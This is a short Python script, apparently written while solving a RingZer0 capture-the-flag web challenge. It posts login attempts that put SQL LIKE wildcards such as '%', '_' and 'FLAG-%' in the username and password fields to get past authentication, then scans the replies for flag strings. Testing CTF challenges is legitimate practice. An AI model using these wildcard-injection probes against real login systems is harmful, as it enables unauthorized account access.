#!/usr/bin/env python3
import html
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def post(login, password):
    data = {"login": "login", "user##login": login, "user##password": password}
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-farmer2-auth-wild/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.read().decode("utf-8", errors="replace")


def main():
    cases = [
        ("Administrator", "%"),
        ("Administrator", "_"),
        ("%", "%"),
        ("_", "_"),
        ("Admin%", "%"),
        ("A%", "%"),
        ("Administrator", "%{"),
        ("Administrator", "FLAG-%"),
    ]
    for login, password in cases:
        text = post(login, password)
        c = clean(text)
        flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
        print(f"\n=== login={login!r} password={password!r} flags={flags} invalid={'Invalid credentials' in c}")
        print(c[:2200])


if __name__ == "__main__":
    main()
